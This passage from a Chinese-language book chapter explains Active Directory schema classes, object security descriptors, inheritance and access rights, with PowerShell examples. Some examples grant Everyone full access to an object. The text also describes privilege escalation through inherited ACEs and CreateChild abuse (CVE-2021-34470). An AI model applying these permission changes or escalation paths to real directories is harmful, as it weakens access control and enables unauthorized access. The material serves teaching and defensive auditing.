o           bf9679ef-0de6-11d0-a285-00aa003049e2 String(Unicode)
l           bf9679a2-0de6-11d0-a285-00aa003049e2 String(Unicode)
seeAlso     bf967a31-0de6-11d0-a285-00aa003049e2 Object(DS-DN)
description bf967950-0de6-11d0-a285-00aa003049e2 String(Unicode)

❸ PS> Get-DsSchemaClass -Parent $cls -Recurse
Name SchemaId                             Attributes
---- --------                             ----------
top  bf967ab7-0de6-11d0-a285-00aa003049e2 125
```


*代码清单 11-14：检查单个类架构类型*

您可以使用 `Name` 参数指定类的 LDAP 名称，或使用 `SchemaId` 参数指定架构标识符。

返回的对象包含一个 `Attributes` 属性，该属性保存了该类的所有属性列表❶。该命令不是包含单独的属性列表，而是为每个属性分配 `Required` 和 `System` 属性，以指示它们来源的列表。

要获取有关属性的更多信息，您可以将它们传递给 `Get-DsSchemaAttribute` 命令，该命令会查找架构属性类型❷。此命令返回 LDAP 名称（`Name`）和架构标识符（`SchemaId`）属性，以及解码后的属性类型（`AttributeType`）。例如，我们可以看到 `uid` 类型是 Unicode 字符串，而 `seeAlso` 类型是包含可分辨名称的字符串。

最后，您可以通过使用 `Parent` 参数并指定现有的类对象来直接查找父类❸。您还可以指定 `Recurse` 参数以递归枚举所有父类。在本例中，唯一的父类是 `top`，但查询更复杂的类（如 `user`）将返回更多架构类。

### 安全描述符

Active Directory 使用 Windows 安全描述符与访问检查机制保护目录对象，并引入目录服务特有的对象类、属性、属性集和操作级权限。LDAP 提供目录访问及相关身份验证机制；目录服务器依据连接的安全上下文和具体目录操作执行适用的授权与约束检查。下面先介绍目录对象安全描述符的查询与存储。

#### 查询目录对象的安全描述符

目录对象具有安全描述符，由 nTSecurityDescriptor 属性表示。该属性来自顶层架构类的定义，并采用安全描述符语法。客户端通过 LDAP 读取时通常接收相应的二进制表示，但能够读取哪些组件仍受请求的安全信息范围及访问权限限制。代码清单 11-15 检查了该属性的架构定义。



```
PS> (Get-DsSchemaClass top).Attributes |
Where-Object Name -Match nTSecurityDescriptor
Name                 Required System
----                 -------- ------
nTSecurityDescriptor     True   True
```


*代码清单 11-15：检查顶层类中的nTSecurityDescriptor属性*

> 注意
>
> *名称nTSecurityDescriptor中的小写字母*n*可能看起来奇怪，但它是正确的。虽然LDAP名称查找不区分大小写，但名称本身是使用小驼峰式命名法定义的。*

要读取安全描述符，用户必须根据其请求的安全描述符部分，获得对象上的`ReadControl`或`AccessSystemSecurity`访问权限。代码清单 11-16展示了检索Active Directory服务器对象安全描述符的两种技术。



```
PS> $root_dn = (Get-ADRootDSE).defaultNamingContext
❶ PS> $obj = Get-ADObject -Identity $root_dn -Properties "nTSecurityDescriptor"
PS> $obj.nTSecurityDescriptor.Access
ActiveDirectoryRights : ReadProperty
InheritanceType       : None
ObjectType            : 00000000-0000-0000-0000-000000000000
InheritedObjectType   : 00000000-0000-0000-0000-000000000000
ObjectFlags           : None
AccessControlType     : Allow
IdentityReference     : Everyone
IsInherited           : False
InheritanceFlags      : None
PropagationFlags      : None
--snip--

❷ PS> Format-Win32SecurityDescriptor -Name $root_dn -Type Ds
Path: DC=mineral,DC=local
Type: DirectoryService
Control: DaclPresent, DaclAutoInherited

<Owner>
 - Name  : BUILTIN\Administrators
 - Sid   : S-1-5-32-544

<Group>
 - Name  : BUILTIN\Administrators
 - Sid   : S-1-5-32-544

<DACL> (Auto Inherited)
 - Type  : AllowedObject
 - Name  : BUILTIN\Pre-Windows 2000 Compatible Access
 - SID   : S-1-5-32-554
 - Mask  : 0x00000010
 - Access: ReadProp
 - Flags : ContainerInherit, InheritOnly
 - ObjectType: 4c164200-20c0-11d0-a768-00aa006e0529
 - InheritedObjectType: 4828cc14-1437-45bc-9b07-ad6f015e5f28
--snip--
```


*代码清单 11-16：访问根对象的安全描述符*

第一种技术使用`nTSecurityDescriptor`查询对象的安全描述符❶。`Get-ADObject`命令会自动将安全描述符转换为.NET `ActiveDirectorySecurity`类的实例，因此我们可以使用`Access`属性显示其DACL。

第二种技术使用`NtObjectManager`模块中的Win32安全描述符命令，指定`Ds`类型和对象的可分辨名称作为路径名。在此示例中，我们使用`Format-Win32SecurityDescriptor`命令❷获取安全描述符并立即格式化。

何时选择使用一种技术而不是另一种？如果您安装了`NtObjectManager`模块，Win32安全描述符命令是更好的选择，因为它们不会修改从安全描述符检索到的信息。例如，您可能会注意到从每个命令返回的DACL中的第一个ACE并不相同。一个属于*Everyone*用户，而另一个属于*BUILTIN\Pre-Windows 2000 Compatible Access*。

差异源于`Get-ADObject`命令用于从其属性返回安全描述符的`ActiveDirectorySecurity`类会自动规范化DACL，然后才允许用户访问。规范化过程可能会隐藏安全配置错误。而Win32命令不会进行任何规范化。

请注意，如果您通过SAM远程服务访问域控制器，实际上您访问的是Active Directory服务器的用户配置，而不是本地SAM数据库。但如果您检查各种受支持对象的安全描述符，SAM远程服务不会返回Active Directory中的那些。相反，LSA会从预定义集合中选择一个安全描述符，选择与目录对象中最匹配的那个。这仅仅是表面现象；最终，任何访问检查都将针对存储在Active Directory服务器中的安全描述符进行。

#### 为新目录对象分配安全描述符

当我们创建新的Active Directory对象时，可以通过为对象的`nTSecurityDescriptor`属性提供字节数组来为其分配安全描述符。代码清单 11-17展示了在以域管理员身份运行PowerShell时如何设置此安全描述符。请勿在生产环境中运行这些命令，因为修改Active Directory可能会产生不利影响。



```
❶ PS> $sd = New-NtSecurityDescriptor -Type DirectoryService
PS> Add-NtSecurityDescriptorAce $sd -KnownSid BuiltinAdministrators
-Access All
PS> $root_dn = (Get-ADRootDSE).defaultNamingContext
❷ PS> $obj = New-ADObject -Type "container" -Name "SDDEMO" -Path $root_dn
-OtherAttributes @{nTSecurityDescriptor=$sd.ToByteArray()} -PassThru
PS> Format-Win32SecurityDescriptor -Name $obj.DistinguishedName -Type Ds
Path: cn=SDDEMO,DC=mineral,DC=local
Type: DirectoryService
Control: DaclPresent, DaclAutoInherited

<Owner>
 - Name  : MINERAL\Domain Admins
 - Sid   : S-1-5-21-146569114-2614008856-3334332795-512

<Group>
 - Name  : MINERAL\Domain Admins
 - Sid   : S-1-5-21-146569114-2614008856-3334332795-512

<DACL> (Auto Inherited)
 ❸ - Type  : Allowed
 - Name  : BUILTIN\Administrators
 - SID   : S-1-5-32-544
 - Mask  : 0x000F01FF
 - Access: Full Access
 - Flags : None

 ❹ - Type  : AllowedObject
 - Name  : BUILTIN\Pre-Windows 2000 Compatible Access
 - SID   : S-1-5-32-554
 - Mask  : 0x00000010
 - Access: ReadProp
 - Flags : ContainerInherit, InheritOnly, Inherited
 - ObjectType: 4c164200-20c0-11d0-a768-00aa006e0529
 - InheritedObjectType: 4828cc14-1437-45bc-9b07-ad6f015e5f28
--snip--
```


*代码清单 11-17：使用安全描述符创建新的Active Directory对象*

我们首先创建一个包含单个ACE的安全描述符，该ACE授予*Administrators*组完全访问权限❶。然后，我们使用`New-ADObject`命令创建一个名为`SDDEMO`的新容器对象❷，并使用`OtherAttributes`参数指定安全描述符。

接下来，我们格式化新对象的安全描述符。如您所见，我们指定的ACE位于DACL的顶部❸，但在我们指定的ACE之后出现了其他ACE❹，这是因为自动继承规则适用于父对象的DACL和SACL。（如第6章所述，您可以指定`DaclProtected`和`SaclProtected`安全描述符控制标志，以防止可继承的ACE应用于对象，但此处我们未这样做。）

如果在创建对象时未指定安全描述符值，会发生什么？在这种情况下，对象将使用默认安全描述符，该描述符取自模式类对象的`defaultSecurityDescriptor`属性。代码清单 11-18展示了如何基于此默认安全描述符属性手动创建新的对象安全描述符。这模拟了Active Directory服务器执行的操作。




```
PS> $root_dn = (Get-ADRootDSE).defaultNamingContext
❶ PS> $cls = Get-DsSchemaClass -Name "container"
❷ PS> $parent = Get-Win32SecurityDescriptor $root_dn -Type Ds
❸ PS> $sd = New-NtSecurityDescriptor -Parent $parent -EffectiveToken
-ObjectType $cls.SchemaId -Creator $cls.DefaultSecurityDescriptor
-Type DirectoryService -AutoInherit DaclAutoInherit, SaclAutoInherit
-Container
PS> Format-NtSecurityDescriptor $sd -Summary
<Owner> : MINERAL\alice
<Group> : MINERAL\Domain Users
<DACL> (Auto Inherited)
MINERAL\Domain Admins: (Allowed)(None)(Full Access)
NT AUTHORITY\SYSTEM: (Allowed)(None)(Full Access)
--snip--

❹ PS> $std_sd = Edit-NtSecurityDescriptor $sd -Standardize -PassThru
❺ PS> Compare-NtSecurityDescriptor $std_sd $sd -Report
WARNING: DACL ACE 1 mismatch.
WARNING: Left : Type Allowed - Flags None - Mask 00020094 - Sid S-1-5-11
WARNING: Right: Type Allowed - Flags None - Mask 000F01FF - Sid S-1-5-18
WARNING: DACL ACE 2 mismatch.
WARNING: Left : Type Allowed - Flags None - Mask 000F01FF - Sid S-1-5-18
WARNING: Right: Type Allowed - Flags None - Mask 00020094 - Sid S-1-5-11
False
```


*代码清单 11-18：创建新的对象安全描述符*

首先，我们获取容器模式类❶。通过检查此类的模式标识符，我们可以确定哪些对象ACE被继承（那些设置了`InheritedObjectType`值的ACE），并识别该类的默认安全描述符。然后，我们从父对象（即根域对象❷）获取安全描述符。

接下来，我们调用`New-NtSecurityDescriptor`，指定父安全描述符、默认安全描述符和对象类型❸。我们还指定自动继承标志，以自动继承任何DACL或SACL ACE，并使用`Container`参数来标识安全描述符将保护一个容器，这确保其使用正确的继承规则。最后，我们可以格式化新创建的安全描述符，该描述符已自动继承了DACL。

新安全描述符的所有者和组SID可能是您预期的：即基于其的Token对象的用户SID和主组SID。然而，情况并非总是如此。如果对象的创建者是Active Directory服务器上的本地管理员，服务器会将所有者和组SID更改为以下SID之一：

***Domain Admins\***    为域根下默认命名上下文中的任何对象设置

***Enterprise Admins\***    为配置命名上下文中的任何对象设置

***Schema Admins\***    为模式命名上下文中的任何对象设置

将所有者和组SID更改为这些值之一可确保林中的资源具有适当的所有者。例如，如果*Enterprise Admins*不是配置对象的默认所有者，林中的不同域管理员可能会创建对象，而另一个域的管理员即使属于正确的组也可能无法访问该对象。

要创建最终的安全描述符，我们必须执行最后一步：标准化。*安全描述符标准化*是Windows Server 2003中引入的一项功能，默认情况下已启用。它确保非继承的ACE始终以二进制比较顺序出现。这与第5章中描述的ACL规范化过程形成对比，后者根据ACE类型而非二进制值对ACE进行排序。因此，具有相同ACE条目的两个规范化ACL可能具有不同的排序。

我们可以使用`Edit-NtSecurityDescriptor`命令和`Standardize`参数来标准化安全描述符❹。但请注意，标准化后的ACL形式并不总是与规范化形式匹配。实际上，如果我们将原始的规范化安全描述符（如代码清单 11-16所示）与标准化后的进行比较，`Compare-NtSecurityDescriptor`命令会显示两个重新排序的ACE❺。理论上，这种差异可能会改变访问检查的结果，但在实践中不太可能发生，因为无论其他ACE排序规则如何，拒绝ACE总是出现在允许ACE之前。

管理员可以通过在目录的特殊`dsHeuristics`属性中设置标志来禁用标准化功能。您可以使用`Get-DsHeuristics` PowerShell命令查询此标志，如代码清单 11-19所示。




```
PS> (Get-DsHeuristics).DontStandardizeSDs
False
```


*代码清单 11-19：检查是否启用了安全描述符标准化*

如果命令返回True，则安全描述符标准化已禁用。

#### 为现有对象分配安全描述符

您可以使用 `Set-Win32SecurityDescriptor` PowerShell 命令，基于对象的可分辨名称来更改现有对象的安全描述符。代码清单 11-20 演示了如何对对象 `CN=SomeObject,DC=mineral,DC=local` 执行此操作。在运行脚本之前，请将此名称更改为 Active Directory 配置中实际存在的对象名称。




```
PS> $dn = "CN=SomeObject,DC=mineral,DC=local"
PS> $sd = New-NtSecurityDescriptor "D:(A;;GA;;;WD)"
PS> Set-Win32SecurityDescriptor $dn -Type Ds -SecurityDescriptor $sd
-SecurityInformation Dacl
```


*代码清单 11-20：使用 Set-Win32SecurityDescriptor 命令设置对象的安全描述符*

该命令向目录服务器发送修改请求，以设置 `NtSecurityDescriptor` 属性。如第 6 章所述，修改安全描述符的用户必须对对象拥有适当的访问权限（例如 `WriteDac` 访问权限），才能写入安全描述符的相应部分。

安全信息标志指定了您可以修改安全描述符的哪些部分。要获取此信息，请请求对象的构造属性 `sDRightsEffective`。`Get-DsSDRightsEffective` PowerShell 命令可公开此属性，如代码清单 11-21 所示。




```
PS> Get-DsSDRightsEffective -DistinguishedName $dn
Owner, Group, Dacl
```


*代码清单 11-21：查询有效的安全信息*

输出表明，当前调用者将获得对所有者、组和 DACL 的写入访问权限。此结果考虑了诸如 `SeTakeOwnershipPrivilege` 之类的特权，该特权允许调用者修改所有者，即使安全描述符未授予 `WriteOwner` 访问权限。目录还允许调用者使用特权绕过某些检查；例如，它可以检查 `SeRestorePrivilege` 以确定调用者是否可以设置任意所有者 SID。

> 注意
>
> *要使用 `Set-Win32SecurityDescriptor` 命令添加或移除 DACL 保护标志，您需要使用 `ProtectedDacl` 或 `UnprotectedDacl` 安全信息标志。这些标志不会直接传递给服务器；相反，它们会设置在安全描述符的控制标志中，然后随描述符一起发送到服务器。*

在代码清单 11-22 中，我们为对象构建了一个新的安全描述符，该描述符基于三个值派生：用户提供的安全描述符、当前安全描述符和父级安全描述符。




```
PS> $root_dn = (Get-ADRootDSE).defaultNamingContext
PS> $user_dn = "CN=Users,$root_dn"
❶ PS> $curr_sd = Get-Win32SecurityDescriptor "CN=Users,$root_dn" -Type Ds
PS> Format-NtSecurityDescriptor $curr_sd -Summary
<Owner> : DOMAIN\Domain Admins
<Group> : DOMAIN\Domain Admins
<DACL> (Auto Inherited)
NT AUTHORITY\SYSTEM: (Allowed)(None)(Full Access)
--snip--

❷ PS> $new_sd = New-NtSecurityDescriptor "D:(A;;GA;;;WD)"
❸ PS> Edit-NtSecurityDescriptor -SecurityDescriptor $curr_sd
-NewSecurityDescriptor $new_sd -SecurityInformation Dacl
-Flags DaclAutoInherit, SaclAutoInherit

PS> $cls = Get-DsObjectSchemaClass $user_dn
PS> $parent = Get-Win32SecurityDescriptor $root_dn -Type Ds
❹ PS> $sd = New-NtSecurityDescriptor -Parent $parent
-ObjectType $cls.SchemaId -Creator $curr_sd -Container
-Type DirectoryService -AutoInherit DaclAutoInherit, SaclAutoInherit,
AvoidOwnerCheck, AvoidOwnerRestriction, AvoidPrivilegeCheck
-EffectiveToken

❺ PS> Edit-NtSecurityDescriptor $sd -Standardize
PS> Format-NtSecurityDescriptor $sd -Summary
<Owner> : DOMAIN\Domain Admins
<Group> : DOMAIN\Domain Admins
<DACL> (Auto Inherited)
Everyone: (Allowed)(None)(Full Access)
--snip--
```


*代码清单 11-22：为对象创建新的安全描述符*

首先，我们获取对象的当前安全描述符。在此示例中，我选择了 `Users` 容器，因为它提供了一个简单的示例 ❶，但您可以选择目录中的任何对象。接下来，我们创建一个新的安全描述符 ❷，并使用 `Edit-NtSecurityDescriptor` PowerShell 命令修改对象现有的安全描述符，将其替换为我们刚刚创建的描述符 ❸。在此命令中，我们必须指定安全信息标志以及自动继承标志。

然后，我们使用修改后的安全描述符作为创建者安全描述符，并使用父级安全描述符和目标对象的类信息进行继承 ❹。我们指定了一些额外的自动继承标志来禁用所有者检查；这确保我们基于原始安全描述符正确设置所有者值。禁用检查并非安全问题，因为调用者必须设置 `Owner` 安全信息标志才能更改所有者，而 `Edit-NtSecurityDescriptor` 会检查所有者 SID，从而防止用户绕过此检查。

现在，我们可以标准化安全描述符并设置其格式 ❺。如您所见，它现在包含 `Everyone` ACE，与我们指定的新安全描述符匹配。此时，服务器还将枚举我们正在修改的安全描述符的任何子对象，并将任何继承更改应用到我们引入的新安全描述符。

请注意，每当父对象的安全描述符更改时，服务器会自动将可继承的 ACE 传播到子对象。此行为与文件和注册表键的行为形成对比，在那些情况下，由 Win32 API 负责手动将继承传播到子对象。自动传播引入了一个有趣的后果：服务器不会检查设置安全描述符的用户是否对子对象拥有适当的访问权限。因此，对层次结构中较高层对象拥有 `WriteDac` 访问权限的用户可以设置新的可继承 ACE，并为自己授予对之前无权访问的子对象的访问权限。

缓解此行为的唯一方法是在对象的安全描述符中设置 `DaclProtected` 控制标志以阻止继承（同时，管理员绝不应向非管理员用户授予 `WriteDac` 访问权限）。

#### 检查安全描述符的继承安全

由于安全描述符是基于对象层次结构分配的，因此可以使用 `Search-Win32SecurityDescriptor` PowerShell 命令定位其继承 ACE 的来源。在 代码清单 11-23 中，我们查找 Users 容器的继承 ACE。




```
PS> $root_dn = (Get-ADRootDSE).defaultNamingContext
PS> $user_dn = "CN=Users,$root_dn"
PS> $cls = Get-DsObjectSchemaClass -DistinguishedName $user_dn
PS> Search-Win32SecurityDescriptor -Name $user_dn -Type Ds
-ObjectType $cls.SchemaId
Name                Depth User                             Access
----                ----- ----                             ------
                    0     NT AUTHORITY\SYSTEM              GenericAll
                    0     MINERAL\Domain Admins            CreateChild|...
                    0     BUILTIN\Account Operators        CreateChild|...
                    0     BUILTIN\Account Operators        CreateChild|...
                    0     BUILTIN\Print Operators          CreateChild|...
                    0     NT AUTHORITY\Authenticated Users GenericRead
                    0     BUILTIN\Account Operators        CreateChild|...
DC=mineral,DC=local 1     BUILTIN\Pre-Windows 2000...      ReadProp
DC=mineral,DC=local 1     BUILTIN\Pre-Windows 2000...      ReadProp
DC=mineral,DC=local 1     BUILTIN\Pre-Windows 2000...      ReadProp
```


*代码清单 11-23：搜索继承 ACE 的来源*

你可以将此命令用于 Active Directory 对象，其使用方式与文件几乎相同。重要区别在于，你必须将 `Type` 属性设置为 `Ds`，以便在服务器上查找 Active Directory 对象。

此外，你还需要使用 `ObjectType` 参数指定继承 ACE 的架构类 GUID；否则，命令可能根本无法找到源 ACE，因为它们很可能是基于对象类型继承的。在我的测试中，当我不指定对象类型时，搜索有时会成功，但在大多数情况下，操作会因无关错误而失败。

### 访问检查

#### 补充原理：AD 对象权限的三个维度

理解 AD 的访问控制，不能只阅读权限名称。对于对象特定 ACE，需要分别确定受托安全主体（Trustee）、访问权类别、GUID 限定的范围，并结合该 ACE 是否对目标对象生效。

![AD 对象特定 ACE 的两个 GUID](./image/diagrams/ad-object-ace-guids.svg)

*补充示意图：以某 OU 上面向用户类后代的普通属性读取规则为例。ObjectType 指定属性范围，InheritedObjectType 指定继承的对象类，二者都不是受托主体的 SID。*

**第一维：谁受到这条规则的约束**

ACE 的 SID 字段标识规则面向的用户、组或其他适用安全主体。访问检查使用有效安全上下文中的 SID 及相应属性进行匹配。目录对象自身的 objectSid 与 DACL 中 ACE 的 Trustee SID 是不同字段：前者标识对象对应的安全主体，后者表达授权规则面向谁。

**第二维：允许或拒绝什么操作**

| 访问权类别 | 典型含义 | ObjectType GUID 的适用含义 |
| --- | --- | --- |
| Read Property / Write Property | 读取或写入属性 | 属性或属性集 |
| Create Child / Delete Child | 创建或删除子对象 | 子对象架构类 |
| Validated Write（Self） | 经过附加语义验证的写入 | 对应验证写入权利 |
| Control Access | 目录服务或应用定义的特殊操作 | 对应控制访问权利 |

未限定 GUID 的 ACE 可能覆盖相应类别的更大范围。GUID 并非独立的授权；它必须与访问掩码、ACE 类型及实际操作结合解释。访问掩码中的 Self（验证写入）与 Trustee SID 字段中的 PRINCIPAL SELF 是两个概念：前者描述操作类型，后者用于适用的主体替换规则。

**第三维：规则对哪些对象生效**

ObjectType 限定访问权针对的类型，例如属性或子对象类。InheritedObjectType 限定继承所适用的架构类。它不会把“读取某项属性”的访问权变成“读取所有用户对象上的全部属性”的权限。ACE 继承标志、目标对象的保护状态及目录服务的继承规则共同决定实际范围。

例如，人事 OU 中有一条允许 HR Readers 读取用户对象 `telephoneNumber` 属性的规则。其语义可以描述为：受托主体是 HR Readers，访问权类别是 Read Property，`ObjectType` 对应 `telephoneNumber` 属性的 `schemaIDGUID`，`InheritedObjectType` 对应 `user` 类的 `schemaIDGUID`，并设置适当的继承范围。还要注意：如果承载 ACE 的 OU 本身不是 `user` 类，而该 ACE 只应对子代用户对象生效，通常还必须设置 `INHERIT_ONLY`，否则 ACE 也可能在 OU 本身生效，意外授予对 OU 的权限。此例仅用于解释字段含义，不是可以直接应用的配置；实际继承结果与其他 ACE 仍需检查。参见 [Microsoft：Setting Rights to Specific Properties of Specific Types of Objects](https://learn.microsoft.com/en-us/windows/win32/ad/setting-rights-to-specific-properties-of-specific-types-of-objects)。

**属性集与服务器约束**

属性集将若干属性组织成共同的授权范围。相关属性定义可以关联属性集 GUID；服务器可以依据适用的属性和属性集规则检查具体属性操作。授予某一属性的访问权与授予整个属性集的访问权并不等价。

DACL 检查通过也不意味着 LDAP 操作一定成功。目录服务器还要处理对象架构、必需属性、语法、值约束和具体操作的额外安全规则。验证写入与普通属性写入的区别，正体现在服务器对操作语义的额外要求上。

阅读目录对象权限时，先确认操作、目标对象及其类，再识别 ACE 的访问掩码、GUID 类型、受托主体与继承状态。不要仅依据工具显示的友好名称推断最终权限。

参考：[MS-DTYP: ACCESS_ALLOWED_OBJECT_ACE](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-dtyp/c79a383c-2b3f-4655-abe7-dcbb7ce0cfbe)、[Control Access Rights](https://learn.microsoft.com/en-us/windows/win32/ad/control-access-rights)、[MS-ADTS](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/)（访问控制及继承相关章节）。

取得对象安全描述符后，需要结合主体安全上下文与目录操作所要求的访问权进行检查。AD DS 定义九类目录对象专用访问权，并支持标准访问权。其中 READ_CONTROL 用于读取安全描述符的相应控制信息（不包含 SACL 的专门访问要求），WRITE_DAC 用于修改 DACL，而不是写入安全描述符的所有字段。以下是目录对象专用访问权：

CreateChild  允许创建新的子对象

DeleteChild  允许删除子对象

List  允许列出子对象

Self  表示验证写入（Validated Write）访问权，允许在服务器定义的适用语义和额外值验证条件下执行指定写入；并非任意属性的普通写入权限。

ReadProp  允许读取属性值

WriteProp  允许写入属性值

DeleteTree  允许删除对象树

ListObject  允许列出特定对象

ControlAccess  授予对目录操作的访问权限

**ObjectType GUID 缺失时的范围：** 对象 ACE 中的 `ObjectType` 是可选字段。它不存在，不等于“GUID 存在但没有匹配对象类型”；前者表示不按某个 GUID 缩小范围，后者则表示该 ACE 不适用于当前对象类型树。对于 AD DS，缺少 `ObjectType` 时，各类对象特定 ACE 按相应普通访问权处理：`CreateChild` / `DeleteChild` 覆盖架构允许的所有子对象类；`ReadProp` / `WriteProp` 覆盖对象的所有属性；`Self` 覆盖该对象关联的所有验证写入；`ControlAccess` 覆盖该对象关联的所有控制访问操作。只有字段中实际存在 GUID 时，服务器才按该 GUID 限定属性、属性集、子对象类或扩展权利。`InheritedObjectType` 是另一个独立字段，只限制哪些子对象类可以继承 ACE，不能代替当前对象上的 `ObjectType` 范围。参见 [MS-ADTS：Access Rights](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/990fb975-ab31-4bc1-8b75-5da132cd4584) 与 [Checking Object-Specific Access](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/3da5080d-de25-4ac8-9f2b-982709253dfb)。

其中一些访问权限比其他权限需要更多的解释。在以下各节中，我们将逐步介绍它们所代表的各种操作，以及如何使用它们来确定用户在目录服务器上可以执行的操作。请注意，这些访问权限的行为也适用于在对象的 SACL 中指定的 ACE，这意味着您应该能够将此处提供的描述应用于审计事件的生成。

#### 创建对象

如果用户获得 CreateChild 访问权限，他们可以为该对象创建子对象。对象的 AllowedObject ACE 决定了用户可以创建哪些类型的子对象。代码清单 11-24 展示了如何为特定对象类型授予 CreateChild 访问权限。




```
PS> $sd = New-NtSecurityDescriptor -Type DirectoryService -Owner "SY"
-Group "SY"
❶ PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type Allowed
-Access List
❷ PS> $user = Get-DsSchemaClass -Name "user"
PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type AllowedObject
-Access CreateChild -ObjectType $user.SchemaId
PS> Format-NtSecurityDescriptor $sd -Summary -SecurityInformation Dacl
-ResolveObjectType
<DACL>
Everyone: (Allowed)(None)(List)
Everyone: (AllowedObject)(None)(CreateChild)(OBJ:User)

❸ PS> Get-NtGrantedAccess $sd -ObjectType $user
CreateChild, List

❹ PS> $cont = Get-DsSchemaClass -Name "container"
PS> Get-NtGrantedAccess $sd -ObjectType $cont
List
```


*代码清单 11-24：测试 CreateChild 对象类型访问*

我们首先创建一个新的安全描述符，并添加一个授予所有人 List 访问权限的 ACE ❶。此 ACE 未指定对象类型，因此它将适用于匹配该 SID 的每个用户。接下来，我们获取用户模式类 ❷，并使用它创建第二个 ACE，该 ACE 授予 CreateChild 访问权限，并将模式标识符指定为对象类型。

我们显示安全描述符以验证我们已创建了正确的 ACE，将 ResolveObjectType 参数传递给 Format-NtSecurityDescriptor 以返回目录对象类型的名称。如果您不使用此参数，命令将打印 GUID，这不太有用；但是请注意，返回这些名称可能非常耗时，并可能导致命令挂起。

我们现在请求安全描述符的最大授予访问权限 ❸，将要检查的对象类型指定为模式类，并获得了 CreateChild 和 List 访问权限。目录服务器在执行子创建操作的访问检查时也会这样做；它将查找正在创建的对象类的模式类标识符，并将其传递给访问检查 API。如果授予了 CreateChild 访问权限，操作将继续进行。

最后，我们重复访问检查，但这次指定容器类 ❹。这次，我们仅获得 List 访问权限——因为我们在要检查的对象类型列表中没有传递用户类的标识符，访问检查忽略了 CreateChild ACE。

如果对象的安全描述符包含一个 ACE，该 ACE 授予 CreateChild 访问权限且未指定对象类型，则用户可以创建任何子对象。然而，仍然存在限制。首先，用户只能创建结构类的新对象；服务器应拒绝从抽象类或辅助类创建对象。其次，每个模式类都有一个可能的父类列表，即 *superiors*，存储在 possSuperiors 和 systemPossSuperiors 属性中。仅当父对象的类在此类列表中时，服务器才允许创建子对象。

由于类继承的规则，确定所有允许的子类可能相当复杂。幸运的是，目录服务器还构造了 possibleInferiors 属性，该属性列出了目录允许作为给定模式类的子类的类。您可以使用 Get-DsSchemaClass PowerShell 命令并带有 Inferior 参数来查询这些类，如 代码清单 11-25 所示。




```
PS> Get-DsSchemaClass "user" -Inferior
Name                          SchemaId                             Attributes
----                          --------                             ----------
ms-net-ieee-80211-GroupPolicy 1cb81863-b822-4379-9ea2-5ff7bdc6386d 3
nTFRSSubscriptions            2a132587-9373-11d1-aebc-0000f80367c1 3
classStore                    bf967a84-0de6-11d0-a285-00aa003049e2 4
ms-net-ieee-8023-GroupPolicy  99a03a6a-ab19-4446-9350-0cb878ed2d9b 3
```


*代码清单 11-25：列出用户模式类的下级类*

代码清单 11-25 显示了用户对象允许的四个子类。尝试创建不在子类列表中的类的对象将导致错误并中止创建操作。管理员可以通过将用户类添加到另一个类的 possSuperiors 属性来更改此列表。

滥用子类

如果用户获得 CreateChild 访问权限，则存在他们可能在预期范围之外配置目录的风险。您应假设授予创建子对象的权限意味着用户可以设置新对象中的任何属性，其中一些属性可能会影响服务器或第三方应用程序做出的安全决策。用户还可以创建具有允许的较低类别的新对象。

创建较低类别对象的能力何时会导致问题？举个例子，我在安装 Exchange 邮件服务器时发现 Active Directory 服务器中添加了一个类，普通用户可以在目录中的现有对象中创建该类。该类又将容器类作为其较低类别，而容器类可能包含安全关键类，如用户或组。请查阅 CVE-2021-34470 以了解此问题的详细信息。

您可以将一个 Get-DsSchemaClass 命令的输出通过管道传递给另一个命令，以构建从父类派生的子类的完整列表：


```
PS> Get-DsSchemaClass user -Inferior | Get-DsSchemaClass -Inferior
```


这将显示如果您拥有 CreateChild 访问权限，您可以创建哪些对象类型。重复此管道操作，直到输出中不再出现新的类。

#### 删除对象

三个访问权限控制删除操作：Delete、DeleteChild 和 DeleteTree。每个权限对应不同的删除操作。Delete 访问权限仅适用于当前对象；如果对象具有子对象，服务器将拒绝删除该对象。（如果用户拥有必要的访问权限，客户端应用程序可以通过递归枚举所有子对象并删除它们来绕过此限制。）

如果用户获得 DeleteChild 访问权限，他们可以删除任何直接子对象，但如果该子对象自身具有子对象，则适用与 Delete 相同的限制。授予 DeleteChild 访问权限的 ACE 可以使用对象类型来限制用户可以删除对象的哪些类。

最后，DeleteTree 访问权限允许用户删除整个对象树，包括根对象。此删除操作完全在服务器端执行，使用特定的树删除命令。如果用户拥有此权限，则无需对子对象拥有任何删除权限。

您可以使用 Remove-ADObject PowerShell 命令删除对象。要使用 DeleteTree 访问权限，必须指定 Recursive 参数。

#### 列出对象

访问权限列表包括两个用于列出对象的权限：List 和 ListObject。这两者之间存在一些差异。默认情况下，如果用户未获得 List 访问权限，则无法检查对象的任何子对象。但是，此限制不具有传递性；例如，如果子对象授予 List 访问权限，则用户可以检查该对象的子对象，即使他们无法从父对象列出该对象本身。（这意味着用户需要知道子对象的名称才能进行检查。）

ListObject 访问权限不适用于父对象，而是适用于单个对象。如果用户对某个对象拥有 ListObject 访问权限，但对父对象没有 List 访问权限，则用户仍然可以列出该对象并与其交互。默认情况下，Active Directory 服务器不检查 ListObject 访问权限，这可能是出于性能原因。

如果用户未获得对象的 List 访问权限，但尝试枚举其子对象，服务器需要对每个子对象执行访问检查，以确定哪些对象通过允许 ListObject 访问权限而可见。对于具有大量子对象的目录对象，这将是非常昂贵的操作。

您可以使用目录中 dsHeuristics 属性中的标志来启用此访问权限。使用 Get-DsHeuristics PowerShell 命令查询该标志：


```
PS> (Get-DsHeuristics).DoListObject
```


如果输出为 True，则 ListObject 访问权限已启用。

#### 读取和写入属性

ReadProp 和 WriteProp 访问权限分别控制对象中属性的读取和写入。可以通过不带对象类型的 ACE 允许读取和写入对象的所有属性。然而，更常见的是，对象允许读取所有属性，但通过将 ACE 的对象类型指定为属性的架构标识符来限制可以写入哪些属性。

代码清单 11-26 展示了如何实现读取和写入属性的访问检查示例。




```
❶ PS> $sd = New-NtSecurityDescriptor -Type DirectoryService -Owner "DA"
-Group "DA"
PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type Allowed
-Access ReadProp
❷ PS> $attr = Get-DsSchemaAttribute -Name "accountExpires"
PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type AllowedObject
